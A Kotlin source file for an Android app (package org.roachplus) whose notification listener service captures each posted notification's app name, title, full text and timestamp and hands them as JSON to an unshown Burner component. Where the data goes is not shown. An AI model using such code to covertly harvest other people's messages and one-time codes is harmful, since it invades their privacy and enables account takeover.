package org.roachplus

import android.app.Notification
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import org.json.JSONObject

class RoachNotifications : NotificationListenerService() {
    override fun onNotificationPosted(sbn: StatusBarNotification) {
        val values = sbn.notification.extras
        val app = runCatching {
            val info = packageManager.getApplicationInfo(sbn.packageName, 0)
            packageManager.getApplicationLabel(info).toString()
        }.getOrDefault(sbn.packageName)
        val text = values.getCharSequence(Notification.EXTRA_BIG_TEXT)
            ?: values.getCharSequence(Notification.EXTRA_TEXT)
            ?: values.getCharSequenceArray(Notification.EXTRA_TEXT_LINES)?.joinToString("\n")
        Burner.notification(JSONObject()
            .put("type", "notification")
            .put("app", app.take(256))
            .put("title", values.getCharSequence(Notification.EXTRA_TITLE)?.toString().orEmpty().take(1024))
            .put("text", text?.toString().orEmpty().take(4096))
            .put("time", sbn.postTime))
    }
}
